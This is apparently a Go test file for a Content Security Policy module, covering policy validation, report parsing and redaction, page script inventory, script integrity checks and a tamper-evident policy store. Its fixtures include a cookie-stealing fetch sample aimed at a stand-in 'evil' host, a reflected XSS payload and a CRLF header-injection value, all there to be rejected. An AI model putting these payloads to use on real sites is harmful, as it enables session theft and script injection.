// Copyright 2026 Under Protection
// SPDX-License-Identifier: AGPL-3.0-only

package csp

import (
	"bytes"
	"compress/gzip"
	"compress/zlib"
	"errors"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"
)

const appJS = "console.log('app');\n"

func policyJSON(extra string) string {
	return `{"version":1,"apps":[{"id":"intranet","hosts":["app.example.com"],"routes":[
	 {"prefix":"/","reportOnly":"default-src 'self'; script-src 'self'; object-src 'none'","learn":true,
	  "scripts":{"mode":"monitor"}},
	 {"prefix":"/secure/","enforce":"default-src 'self'; script-src 'self' ` + Hash([]byte("var x=1;")) + `; object-src 'none'"` + extra + `,
	  "scripts":{"mode":"enforce","approved":{"/secure/app.js":["` + Digest([]byte(appJS)) + `"]}}}]}]}`
}

func mustPolicy(t *testing.T, raw string) *Policy {
	t.Helper()
	p, err := ParsePolicy([]byte(raw))
	if err != nil {
		t.Fatal(err)
	}
	return p
}

// ST-648, ST-651: BK-CP01..CP05 (strict policy file, no header injection, no unsafe script source in enforce).
func TestParsePolicy(t *testing.T) {
	p := mustPolicy(t, policyJSON(""))
	if p.ReportPath != DefaultReportPath || p.MaxScriptBytes != DefaultMaxScriptBytes {
		t.Fatalf("defaults: %+v", p)
	}
	if _, r := p.Lookup("APP.example.com", "/secure/x"); r == nil || r.Prefix != "/secure/" {
		t.Fatalf("longest prefix wins, host case-insensitive: %+v", r)
	}
	if a, r := p.Lookup("other.example.com", "/"); a != nil || r != nil {
		t.Fatal("unknown host gets nothing")
	}
	bad := map[string]string{
		"unsafe-inline in enforce": strings.Replace(policyJSON(""), "script-src 'self' ", "script-src 'self' 'unsafe-inline' ", 1),
		"unsafe-eval in default":   strings.Replace(policyJSON(""), `"enforce":"default-src 'self'; script-src 'self' `+Hash([]byte("var x=1;"))+`;`, `"enforce":"default-src 'self' 'unsafe-eval';`, 1),
		"wildcard script":          strings.Replace(policyJSON(""), "script-src 'self' ", "script-src * ", 1),
		"comma splits policy":      strings.Replace(policyJSON(""), "object-src 'none'\"", "object-src 'none', script-src *\"", 1),
		"unknown directive":        strings.Replace(policyJSON(""), "object-src 'none'\"", "objekt-src 'none'\"", 1),
		"repeated directive":       strings.Replace(policyJSON(""), "object-src 'none'\"", "object-src 'none'; object-src *\"", 1),
		"stray quote":              strings.Replace(policyJSON(""), "object-src 'none'\"", "object-src 'none\"", 1),
		"bad digest":               strings.Replace(policyJSON(""), Digest([]byte(appJS)), "abc", 1),
		"duplicate key":            strings.Replace(policyJSON(""), `"version":1,`, `"version":1,"version":2,`, 1),
		"unknown field":            strings.Replace(policyJSON(""), `"version":1,`, `"version":1,"autoApprove":true,`, 1),
		"report path outside":      strings.Replace(policyJSON(""), `"version":1,`, `"version":1,"reportPath":"/csp",`, 1),
		"version zero":             strings.Replace(policyJSON(""), `"version":1,`, `"version":0,`, 1),
		"control char":             strings.Replace(policyJSON(""), "object-src 'none'\"", "object-src 'none'\\r\\nset-cookie: a=b\"", 1),
	}
	for name, raw := range bad {
		if _, err := ParsePolicy([]byte(raw)); !errors.Is(err, ErrPolicy) {
			t.Errorf("%s: want ErrPolicy, got %v", name, err)
		}
	}
	// the operator may keep an unsafe source with an owner and a reason
	ok := strings.Replace(policyJSON(`,"unsafeAccepted":"ana: legacy menu uses eval until the vendor patch"`), "script-src 'self' ", "script-src 'self' 'unsafe-eval' ", 1)
	if _, err := ParsePolicy([]byte(ok)); err != nil {
		t.Fatalf("unsafe with reason: %v", err)
	}
	// report-only may carry unsafe sources: it blocks nothing
	ro := strings.Replace(policyJSON(""), `"reportOnly":"default-src 'self';`, `"reportOnly":"default-src 'self' 'unsafe-inline';`, 1)
	if _, err := ParsePolicy([]byte(ro)); err != nil {
		t.Fatalf("report-only with unsafe: %v", err)
	}
}

// ST-641: BK-CP10..CP12 (appended, never replacing; HTML only; reporting destinations).
func TestHeaders(t *testing.T) {
	p := mustPolicy(t, policyJSON(""))
	_, r := p.Lookup("app.example.com", "/secure/")
	hs := p.Headers(r)
	if len(hs) != 2 || hs[0].Name != "reporting-endpoints" || hs[1].Name != "content-security-policy" {
		t.Fatalf("%+v", hs)
	}
	if !strings.HasSuffix(hs[1].Value, "; report-uri /__possessio/csp-report; report-to possessio-csp") {
		t.Fatalf("reporting appended: %q", hs[1].Value)
	}
	if got := withReporting("default-src 'self'; report-uri /mine", "/x"); got != "default-src 'self'; report-uri /mine" {
		t.Fatalf("own report destination kept: %q", got)
	}
	_, r = p.Lookup("app.example.com", "/")
	if hs := p.Headers(r); len(hs) != 2 || hs[1].Name != "content-security-policy-report-only" {
		t.Fatalf("%+v", hs)
	}
	if p.Headers(nil) != nil || p.Headers(&Route{}) != nil {
		t.Fatal("no route or no policy: nothing")
	}
	for ct, want := range map[string]bool{"text/html; charset=utf-8": true, "application/xhtml+xml": true,
		"application/json": false, "": false, "text/htmlx": false} {
		if IsDocument(ct) != want {
			t.Errorf("IsDocument(%q)", ct)
		}
	}
	if !IsScript("application/javascript; charset=utf-8") || !IsScript("text/javascript") || IsScript("text/plain") {
		t.Fatal("IsScript")
	}
}

// ST-645, ST-646: BK-CP20..CP23 (reports minimized; malformed refused).
func TestParseReportsMinimizes(t *testing.T) {
	legacy := `{"csp-report":{"document-uri":"https://app.example.com/conta?cpf=12345678900#x","referrer":"https://app.example.com/login?token=abc",
	 "violated-directive":"script-src-elem","effective-directive":"script-src-elem","original-policy":"default-src 'self'",
	 "blocked-uri":"https://evil.example.net/steal.js?c=SESSION","source-file":"https://app.example.com/js/menu.js?v=3",
	 "line-number":12,"column-number":4,"disposition":"report","script-sample":"fetch('//evil/'+document.cookie)"}}`
	vs, err := ParseReports("application/csp-report", []byte(legacy))
	if err != nil || len(vs) != 1 {
		t.Fatal(vs, err)
	}
	v := vs[0]
	want := Violation{Document: "/conta", Directive: "script-src-elem", Blocked: "https://evil.example.net",
		Source: "/js/menu.js", Line: 12, Column: 4, Disposition: "report", HadSample: true}
	if v != want {
		t.Fatalf("got %+v want %+v", v, want)
	}
	api := `[{"type":"csp-violation","age":1,"url":"https://app.example.com/a","user_agent":"UA","body":{
	  "documentURL":"https://app.example.com/a?x=1","blockedURL":"inline","effectiveDirective":"script-src-elem",
	  "disposition":"enforce","sample":"alert(1)"}},{"type":"deprecation","body":{}},
	 {"type":"csp-violation","body":{"documentURL":"https://app.example.com/b","blockedURL":"https://app.example.com/img/a.png?u=1",
	  "effectiveDirective":"img-src","disposition":"report"}}]`
	vs, err = ParseReports("application/reports+json", []byte(api))
	if err != nil || len(vs) != 2 || vs[0].Blocked != "inline" || vs[0].Disposition != "enforce" || vs[1].Blocked != "/img/a.png" {
		t.Fatalf("%+v %v", vs, err)
	}
	// BK-CP22: same-origin paths lose path parameters and segments that look like tokens
	api = `[{"type":"csp-violation","body":{"documentURL":"https://app.example.com/reset/Zx9aQ2LmP0kT7vB4nR8sW1yD/ok;jsessionid=1A2B",
	  "blockedURL":"https://app.example.com/obj/0123456789abcdef/img.png","sourceFile":"https://app.example.com/js/app.js;v=1",
	  "effectiveDirective":"img-src","disposition":"report"}}]`
	vs, err = ParseReports("application/reports+json", []byte(api))
	if err != nil || len(vs) != 1 || vs[0].Document != "/reset/:token/ok" || vs[0].Blocked != "/obj/:token/img.png" || vs[0].Source != "/js/app.js" {
		t.Fatalf("%+v %v", vs, err)
	}
	for in, want := range map[string]string{"/jquery-3.6.0.min.js": "/jquery-3.6.0.min.js", "/configuracoes/gerais": "/configuracoes/gerais",
		"/u/550e8400-e29b-41d4-a716-446655440000/": "/u/:token/", "/a/Relatorio2024Q1x": "/a/:token", "/a/b;x=1/c": "/a/b"} {
		if got := RedactPath(in); got != want {
			t.Errorf("RedactPath(%q) = %q, want %q", in, got, want)
		}
	}
	for name, c := range map[string][2]string{
		"wrong type":   {"text/plain", legacy},
		"bad json":     {"application/csp-report", "{"},
		"too large":    {"application/csp-report", strings.Repeat(" ", MaxReportBytes+1)},
		"bad doc":      {"application/csp-report", `{"csp-report":{"document-uri":"","effective-directive":"img-src"}}`},
		"bad dir":      {"application/csp-report", `{"csp-report":{"document-uri":"https://a/x","effective-directive":"evil-src"}}`},
		"too many api": {"application/reports+json", "[" + strings.Repeat(`{"type":"x"},`, MaxReportsPerPOS) + `{"type":"x"}]`},
	} {
		if _, err := ParseReports(c[0], []byte(c[1])); !errors.Is(err, ErrReport) {
			t.Errorf("%s: %v", name, err)
		}
	}
	if w := where("data:image/png;base64,AAAA", "a"); w != "data:" {
		t.Fatal(w)
	}
}

// ST-644: BK-CP21, BK-CP24.
func TestLimiterAndDedup(t *testing.T) {
	now := time.Unix(0, 0)
	l := NewLimiter(2, 1, 3, 0, func() time.Time { return now })
	for i, want := range []bool{true, true, false} { // rajada de 2 por endereço
		if got := l.Allow("a"); got != want {
			t.Fatalf("per address burst of 2: call %d = %v", i+1, got)
		}
	}
	if !l.Allow("b") || l.Allow("c") {
		t.Fatal("global cap of 3")
	}
	d := NewDedup(2)
	if !d.First("k1") || d.First("k1") || d.First("k1") || !d.First("k2") || d.First("k3") {
		t.Fatal("dedup")
	}
	rep, over := d.Flush()
	if rep["k1"] != 2 || len(rep) != 1 || over != 1 || !d.First("k1") {
		t.Fatalf("%v %d", rep, over)
	}
}

// ST-643, ST-650: BK-CP40, BK-CP41, BK-CP46 (read-only inventory, reflection filter).
func TestInventory(t *testing.T) {
	page := `<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="x">
	<script src="/js/app.js?v=2"></script><script src="https://cdn.example.org/lib.js"></script>
	<script>var x=1;</script><script type="application/ld+json">{"a":1}</script>
	<link rel="stylesheet" href="https://fonts.example.org/a.css"><style>p{color:red}</style>
	</head><body style="margin:0" onload="init()"><img src="data:image/png;base64,AA"><img src="/i.png">
	<a href="javascript:void(0)">x</a><iframe src="https://pay.example.com/w"></iframe>
	<form action="https://sso.example.com/login"></form><form></form><object data="x"></object><base href="/"></body></html>`
	items := Inventory([]byte(page), "app.example.com", 1<<20)
	have := map[Item]bool{}
	for _, it := range items {
		have[it] = true
	}
	for _, want := range []Item{
		{KindScriptSrc, "/js/app.js"}, {KindScriptSrc, "https://cdn.example.org"}, {KindScriptInline, Hash([]byte("var x=1;"))},
		{KindStyleSrc, "https://fonts.example.org"}, {KindStyleInline, Hash([]byte("p{color:red}"))}, {KindStyleAttr, "present"},
		{KindHandler, "onload"}, {KindImgSrc, "data:"}, {KindImgSrc, "/i.png"}, {KindJSURL, "a"},
		{KindFrameSrc, "https://pay.example.com"}, {KindFormAction, "https://sso.example.com"}, {KindFormAction, "/"},
		{KindObject, "object"}, {KindBase, "/"}, {KindMetaCSP, "present"},
	} {
		if !have[want] {
			t.Errorf("missing %+v in %+v", want, items)
		}
	}
	if have[Item{KindScriptInline, Hash([]byte(`{"a":1}`))}] {
		t.Error("a JSON data block is not a script")
	}
	// reflected injection: the inline script and the foreign script came from the request, they are not learned
	xss := `<p>Resultado: <script>window.xss=1</script><script src="https://evil.example.net/x.js"></script></p><script>var ok=1</script>`
	target := DecodeTarget("/search?q=%3Cscript%3Ewindow.xss%3D1%3C%2Fscript%3E%3Cscript+src%3D%22https%3A%2F%2Fevil.example.net%2Fx.js%22%3E")
	got := InventoryOf([]byte(xss), "app.example.com", 1<<20, target)
	if len(got) != 1 || got[0] != (Item{KindScriptInline, Hash([]byte("var ok=1"))}) {
		t.Fatalf("reflected pieces learned: %+v", got)
	}
	cut := Inventory([]byte(page), "app.example.com", 100)
	if cut[0] != (Item{KindTruncated, "maxBytes"}) {
		t.Fatalf("%+v", cut)
	}
}

// ST-640, ST-649: BK-CP30..CP36.
func TestDecodeAndCheckScript(t *testing.T) {
	var gz, zl bytes.Buffer
	w := gzip.NewWriter(&gz)
	_, _ = w.Write([]byte(appJS))
	_ = w.Close()
	z := zlib.NewWriter(&zl)
	_, _ = z.Write([]byte(appJS))
	_ = z.Close()
	for enc, body := range map[string][]byte{"": []byte(appJS), "gzip": gz.Bytes(), "deflate": zl.Bytes()} {
		out, err := Decode(enc, body, 1<<20)
		if err != nil || string(out) != appJS {
			t.Errorf("%s: %q %v", enc, out, err)
		}
	}
	if _, err := Decode("br", []byte("x"), 10); !errors.Is(err, ErrUnverifiable) {
		t.Error("br is unverifiable")
	}
	if _, err := Decode("gzip", gz.Bytes(), 5); !errors.Is(err, ErrUnverifiable) {
		t.Error("decoded size is capped (gzip bomb)")
	}
	p := mustPolicy(t, policyJSON(""))
	_, enf := p.Lookup("app.example.com", "/secure/app.js")
	_, mon := p.Lookup("app.example.com", "/js/x.js")
	cases := []struct {
		r      *Route
		path   string
		digest string
		want   ScriptVerdict
	}{
		{enf, "/secure/app.js", Digest([]byte(appJS)), ScriptVerdict{}},
		{enf, "/secure/app.js", Digest([]byte("tampered")), ScriptVerdict{"script.changed", true}},
		{enf, "/secure/new.js", Digest([]byte("x")), ScriptVerdict{"script.unlisted", true}},
		{enf, "/secure/app.js", "", ScriptVerdict{"script.unverifiable", true}},
		{mon, "/js/x.js", Digest([]byte("x")), ScriptVerdict{"script.unlisted", false}},
		{mon, "/js/x.js", "", ScriptVerdict{"script.unverifiable", false}},
		{nil, "/x.js", "", ScriptVerdict{}},
	}
	for i, c := range cases {
		if got := CheckScript(c.r, c.path, c.digest); got != c.want {
			t.Errorf("%d: %+v want %+v", i, got, c.want)
		}
	}
	enf.Scripts.Unlisted = "allow"
	if got := CheckScript(enf, "/secure/new.js", "d"); got.Refuse {
		t.Error("unlisted allowed")
	}
	for in, want := range map[string]string{"gzip, deflate, br, zstd": "gzip, deflate", "br": "identity",
		"gzip;q=1.0, br;q=0.9": "gzip;q=1.0", "": "identity"} {
		if got := StripEncodings(in); got != want {
			t.Errorf("StripEncodings(%q)=%q", in, got)
		}
	}
}

// ST-647, ST-648: BK-CP50..CP54.
func TestStoreApproveRollbackTamper(t *testing.T) {
	dir := t.TempDir()
	s := Store{Dir: dir}
	now := time.Date(2030, 1, 1, 0, 0, 0, 0, time.UTC)
	if _, err := s.Approve([]byte(policyJSON("")), "", "x", now); err == nil {
		t.Fatal("who is required")
	}
	v1, err := s.Approve([]byte(policyJSON("")), "ana", "first", now)
	if err != nil || v1 != 1 {
		t.Fatal(v1, err)
	}
	tighter := strings.Replace(policyJSON(""), `"mode":"monitor"`, `"mode":"enforce"`, 1)
	v2, err := s.Approve([]byte(tighter), "ana", "scripts to enforce", now)
	if err != nil || v2 != 2 {
		t.Fatal(v2, err)
	}
	p, err := s.Current()
	if err != nil || p.Version != 2 {
		t.Fatal(p, err)
	}
	if back, err := s.Rollback("bia", "menu broke", now); err != nil || back != 1 {
		t.Fatal(back, err)
	}
	if p, err := s.Current(); err != nil || p.Version != 1 {
		t.Fatal(p, err)
	}
	if _, err := s.Rollback("bia", "again", now); err == nil {
		t.Fatal("nothing before version 1")
	}
	v3, _ := s.Approve([]byte(tighter), "ana", "fixed", now)
	if v3 != 3 {
		t.Fatal(v3)
	}
	h, err := s.History()
	if err != nil || len(h) != 4 || h[2].Action != "rollback" || h[3].From != 1 {
		t.Fatalf("%+v %v", h, err)
	}
	// a version edited in place after approval is refused
	root, err := os.OpenRoot(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer func() { _ = root.Close() }()
	const vp = "versions/3.json"
	raw, _ := root.ReadFile(vp)
	if err := root.WriteFile(vp, bytes.Replace(raw, []byte(`"enforce"`), []byte(`"monitor"`), 1), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := s.Current(); !errors.Is(err, ErrStore) {
		t.Fatalf("tamper: %v", err)
	}
	_ = root.WriteFile(vp, raw, 0o600)
	// current pointing to an older version without a rollback is refused
	_ = os.WriteFile(filepath.Join(dir, "current"), []byte("2\n"), 0o600)
	if _, err := s.Current(); !errors.Is(err, ErrStore) {
		t.Fatalf("current out of history: %v", err)
	}
	_ = os.WriteFile(filepath.Join(dir, "current"), []byte("3\n"), 0o600)
	// a history line rewritten breaks the chain
	hr, _ := root.ReadFile("history.jsonl")
	_ = root.WriteFile("history.jsonl", bytes.Replace(hr, []byte(`"by":"bia"`), []byte(`"by":"eve"`), 1), 0o600)
	if _, err := s.History(); !errors.Is(err, ErrStore) {
		t.Fatalf("chain: %v", err)
	}
}

// ST-642, ST-643, ST-645: BK-CP42..CP45.
func TestLearnerNeverProposesUnsafe(t *testing.T) {
	l := NewLearner()
	t0 := time.Date(2030, 1, 1, 0, 0, 0, 0, time.UTC)
	l.Add(Event{Time: t0, Event: "csp.inventory", App: "a", Route: "/", Items: []Item{
		{KindScriptSrc, "https://cdn.example.org"}, {KindScriptSrc, "/js/app.js"}, {KindScriptInline, Hash([]byte("x"))},
		{KindHandler, "onclick"}, {KindJSURL, "a"}, {KindImgSrc, "data:"}, {KindStyleAttr, "present"}, {KindObject, "embed"}}})
	l.Add(Event{Time: t0, Event: "csp.violation", App: "a", Route: "/", Violation: &Violation{Document: "/", Directive: "connect-src",
		Blocked: "https://api.example.org", Disposition: "report"}})
	l.Add(Event{Time: t0, Event: "csp.violation", App: "a", Route: "/", Violation: &Violation{Document: "/", Directive: "script-src-elem",
		Blocked: "inline", Disposition: "report"}})
	l.Add(Event{Time: t0, Event: "csp.violation", App: "a", Route: "/", Violation: &Violation{Document: "/", Directive: "script-src",
		Blocked: "eval", Disposition: "report"}})
	l.Add(Event{Event: "script.seen", App: "a", Route: "/", Path: "/js/app.js", Digest: "d1"})
	l.Add(Event{Event: "script.seen", App: "a", Route: "/", Path: "/js/menu.js", Digest: "m1"})
	l.Add(Event{Event: "script.seen", App: "a", Route: "/", Path: "/js/menu.js", Digest: "m2"})
	l.Add(Event{Event: "script.unlisted", App: "a", Route: "/", Path: "/js/other.js", Digest: "o1"}) // below the threshold: ignored
	cs := l.Candidates()
	if len(cs) != 1 {
		t.Fatal(cs)
	}
	c := cs[0]
	for _, frag := range []string{"script-src 'self' " + Hash([]byte("x")) + " https://cdn.example.org", "connect-src 'self' https://api.example.org",
		"img-src 'self' data:", "object-src 'none'", "frame-ancestors 'self'", "base-uri 'self'"} {
		if !strings.Contains(c.Policy, frag) {
			t.Errorf("policy %q lacks %q", c.Policy, frag)
		}
	}
	for _, bad := range []string{"unsafe", "*", "/js/app.js"} {
		if strings.Contains(c.Policy, bad) {
			t.Errorf("policy %q must not contain %q", c.Policy, bad)
		}
	}
	if len(c.Scripts) != 1 || c.Scripts["/js/app.js"][0] != "d1" || len(c.Conflict["/js/menu.js"]) != 2 {
		t.Fatalf("scripts %v conflict %v", c.Scripts, c.Conflict)
	}
	if len(c.Notes) < 4 {
		t.Fatalf("notes %v", c.Notes)
	}
	// the candidate itself is a valid enforce policy
	if _, err := ParseDirectives(c.Policy); err != nil {
		t.Fatal(err)
	}
	if u := unsafeSources(mustDirectives(t, c.Policy)); len(u) > 0 {
		t.Fatal(u)
	}
}

func mustDirectives(t *testing.T, s string) []Directive {
	t.Helper()
	d, err := ParseDirectives(s)
	if err != nil {
		t.Fatal(err)
	}
	return d
}

func FuzzInventoryNeverPanics(f *testing.F) {
	f.Add([]byte(`<script>var a</script><img src="/x"><form action="javascript:1">`))
	f.Add([]byte(`<scr<script>ipt>`))
	f.Fuzz(func(t *testing.T, b []byte) {
		_ = Inventory(b, "app.example.com", 4096)
	})
}

func FuzzParseReportsNeverPanics(f *testing.F) {
	f.Add("application/csp-report", []byte(`{"csp-report":{"document-uri":"https://a/b","effective-directive":"img-src","blocked-uri":"x:y"}}`))
	f.Add("application/reports+json", []byte(`[{"type":"csp-violation","body":{"documentURL":"/a","effectiveDirective":"script-src"}}]`))
	f.Add("application/csp-report", []byte(`{"csp-report":{"document-uri":"/a","violated-directive":" "}}`))
	f.Fuzz(func(t *testing.T, ct string, b []byte) {
		vs, err := ParseReports(ct, b)
		if err == nil {
			for _, v := range vs {
				if strings.ContainsAny(v.Document+v.Blocked+v.Source, "?\r\n") && !strings.Contains(v.Blocked, "invalid") {
					if strings.Contains(v.Document, "?") || strings.ContainsAny(v.Blocked+v.Source, "\r\n") {
						t.Fatalf("not minimized: %+v", v)
					}
				}
			}
		}
	})
}

// ST-644, ST-645: BK-CP21. The report body is read only by the strict parser: duplicate members, unknown members,
// wrong types and trailing data are refused in both formats, and the size is checked before any parsing.
func TestParseReportsStrict(t *testing.T) {
	okLegacy := `{"csp-report":{"document-uri":"https://app.example.com/a","effective-directive":"script-src-elem","blocked-uri":"inline","disposition":"enforce","referrer":"","original-policy":"default-src 'self'","status-code":200,"line-number":3}}`
	okAPI := `[{"age":10,"type":"csp-violation","url":"https://app.example.com/a","user_agent":"UA","body":{"documentURL":"https://app.example.com/a","effectiveDirective":"script-src-elem","blockedURL":"inline","disposition":"enforce","statusCode":200,"originalPolicy":"x","referrer":"","sample":"","lineNumber":1,"columnNumber":2}},
	 {"age":1,"type":"deprecation","url":"https://app.example.com/a","body":{"id":"x","anything":{"else":1}}}]`
	if vs, err := ParseReports("application/csp-report", []byte(okLegacy)); err != nil || len(vs) != 1 {
		t.Fatalf("legacy with every known member: %v %+v", err, vs)
	}
	if vs, err := ParseReports("application/reports+json", []byte(okAPI)); err != nil || len(vs) != 1 {
		t.Fatalf("api with another report type ignored: %v %+v", err, vs)
	}
	bad := map[string][2]string{
		"legacy duplicate member":      {"application/csp-report", strings.Replace(okLegacy, `"disposition":"enforce"`, `"disposition":"enforce","disposition":"report"`, 1)},
		"legacy duplicate top":         {"application/csp-report", `{"csp-report":{"document-uri":"https://app.example.com/a","effective-directive":"img-src","blocked-uri":"https://x.example","disposition":"report"},"csp-report":{}}`},
		"legacy unknown member":        {"application/csp-report", strings.Replace(okLegacy, `"line-number":3`, `"line-number":3,"x-evil":"1"`, 1)},
		"legacy unknown top":           {"application/csp-report", `{"csp-report":{"document-uri":"https://app.example.com/a","effective-directive":"img-src","blocked-uri":"https://x.example","disposition":"report"},"extra":1}`},
		"legacy wrong type":            {"application/csp-report", strings.Replace(okLegacy, `"line-number":3`, `"line-number":"3"`, 1)},
		"legacy negative line":         {"application/csp-report", strings.Replace(okLegacy, `"line-number":3`, `"line-number":-3`, 1)},
		"legacy trailing data":         {"application/csp-report", okLegacy + `{}`},
		"api duplicate member in body": {"application/reports+json", strings.Replace(okAPI, `"lineNumber":1`, `"lineNumber":1,"lineNumber":2`, 1)},
		"api duplicate member top":     {"application/reports+json", strings.Replace(okAPI, `"age":10,`, `"age":10,"age":11,`, 1)},
		"api unknown member in body":   {"application/reports+json", strings.Replace(okAPI, `"lineNumber":1`, `"lineNumber":1,"cookie":"s"`, 1)},
		"api unknown member top":       {"application/reports+json", strings.Replace(okAPI, `"age":10,`, `"age":10,"x":1,`, 1)},
		"api not a list":               {"application/reports+json", `{"type":"csp-violation"}`},
		"api closes the wrapper":       {"application/reports+json", `[]},"r":[`},
		"api adds a wrapper member":    {"application/reports+json", `[],"x":1`},
		"oversize before parsing":      {"application/csp-report", `{"csp-report":{"document-uri":"` + strings.Repeat("a", MaxReportBytes) + `"}}`},
		"empty":                        {"application/csp-report", ``},
		"invalid utf-8":                {"application/csp-report", strings.Replace(okLegacy, `inline`, "inl\xffine", 1)},
	}
	for name, c := range bad {
		if _, err := ParseReports(c[0], []byte(c[1])); !errors.Is(err, ErrReport) {
			t.Errorf("%s: accepted", name)
		}
	}
	// the event log is read strictly too
	if _, err := DecodeEvent([]byte(`{"t":"2026-03-02T09:00:00Z","event":"a","event":"b"}`)); err == nil {
		t.Fatal("event with a duplicate member accepted")
	}
	if _, err := DecodeEvent([]byte(`{"t":"2026-03-02T09:00:00Z","event":"a","x":1}`)); err == nil {
		t.Fatal("event with an unknown member accepted")
	}
}

// ST-644, BK-CP21: relatório legado sem effective-directive e com violated-directive vazio ou só espaços é recusado,
// nunca derruba o parser (achado do fuzz FuzzParseReportsNeverPanics).
func TestParseReportsEmptyViolatedDirective(t *testing.T) {
	for _, vd := range []string{"", " ", "\t \n"} {
		body := `{"csp-report":{"document-uri":"https://app.example.com/a","violated-directive":` + strconv.Quote(vd) + `}}`
		vs, err := ParseReports("application/csp-report", []byte(body))
		if !errors.Is(err, ErrReport) || vs != nil {
			t.Fatalf("violated-directive %q: %v %+v", vd, err, vs)
		}
	}
}
